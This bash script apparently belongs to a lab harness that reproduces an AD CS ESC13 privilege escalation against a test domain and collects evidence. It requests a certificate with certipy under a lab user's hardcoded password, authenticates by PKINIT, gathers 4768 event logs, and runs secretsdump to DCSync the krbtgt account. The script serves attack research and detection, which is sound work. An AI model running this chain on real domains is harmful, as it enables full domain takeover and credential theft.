#!/usr/bin/env bash
# 4bc/36-esc13.sh - row 36. ESC13: request, TGT, PAC RIDs, 4768 with cert
# info, PKINIT with the old certificate after the OID link is removed.
set -uo pipefail
cd "$(dirname "$0")"
source ./lib.sh
OUT="$EVID/36-esc13"; mkdir -p "$OUT"
guard_branch esc-full "$DC01_NAME"
push "$DC01_NAME" "$LAB/r3/ps/r3-24-dc-oid-link.ps1"
push "$DC01_NAME" "$LAB/4bc/ps/4bc-27-dc-window.ps1"
push "$DC01_NAME" "$LAB/ps/2A-05-verify-ldap.ps1"

log "alice mail + template/OID state + domain ACL for ESC13-Admins"
gc "$DC01_NAME" 200000 -Command "
Set-ADUser alice -EmailAddress 'alice@lab.local'
'MAIL=' + (Get-ADUser alice -Properties mail).mail
& 'C:\lab\2A-05-verify-ldap.ps1' 2>&1 | Select-String -Pattern 'published =' | ForEach-Object { \$_.Line }
\$acl = Get-Acl 'AD:DC=lab,DC=local'
\$acl.Access | Where-Object { \$_.IdentityReference -like '*ESC13*' } | ForEach-Object { 'DOMAIN_ACE ' + \$_.IdentityReference + ' ' + \$_.ActiveDirectoryRights + ' ' + \$_.ObjectType }
" | tee "$OUT/dc-state.txt" | tail -8
pull "$DC01_NAME" 'C:\lab\export\2A-05-verify-ldap.txt' "$OUT/verify-ldap.txt" 2>/dev/null || true

log "request ESC13-IssuancePolicy as alice"
kali "cd /tmp/r3/4bc && rm -f esc13.pfx esc13.pem esc13.ccache; timeout 120 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template ESC13-IssuancePolicy -out esc13 > esc13-req.txt 2>&1; echo RC=\$? >> esc13-req.txt; \
 certipy cert -pfx esc13.pfx -nokey -out esc13.pem >/dev/null 2>&1; openssl x509 -in esc13.pem -text -noout > esc13-cert.txt 2>&1; grep -a '1.3.6.1.4.1.311.21.8' esc13-cert.txt | head -3"
pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1
grep -a "Request ID\|Got certificate\|Certificate Policies" "$OUT/kali/esc13-req.txt" | head -4
grep -a -A2 "Certificate Policies" "$OUT/kali/esc13-cert.txt" | head -6

log "PKINIT with the ESC13 certificate"
kali "cd /tmp/r3/4bc && KRB5CCNAME=/tmp/r3/4bc/esc13.ccache timeout 150 certipy auth -pfx esc13.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 > esc13-before.txt 2>&1; echo RC=\$? >> esc13-before.txt"
pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1
summary_auth "$OUT/kali/esc13-before.txt"

log "4768 window for the request/auth (last 10 min)"
gc "$DC01_NAME" 200000 -Command "& 'C:\lab\4bc-27-dc-window.ps1' -Start ((Get-Date).AddMinutes(-10).ToString('dd/MM/yyyy HH:mm:ss')) -End ((Get-Date).AddMinutes(1).ToString('dd/MM/yyyy HH:mm:ss')) -Tag esc13before" | tail -2
pull "$DC01_NAME" 'C:\lab\export\4bc-sec-esc13before.txt' "$OUT/dc-events-before-counts.txt"
pull "$DC01_NAME" 'C:\lab\export\4bc-sec-esc13before.xml'  "$OUT/dc-events-before.xml"

log "DCSync as alice through the linked group (proof the PAC carries the SID)"
kali "cd /tmp/r3/4bc && KRB5CCNAME=/tmp/r3/4bc/esc13.ccache timeout 180 secretsdump.py -k -no-pass -just-dc-user krbtgt 'lab.local/alice@DC01.lab.local' -dc-ip 10.0.0.10 > esc13-dcsync.txt 2>&1; echo RC=\$? >> esc13-dcsync.txt"
pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1
grep -aE "krbtgt|aes256|RC=|error|Error|denied" "$OUT/kali/esc13-dcsync.txt" | head -6
log "ROW36_PART1_DONE"
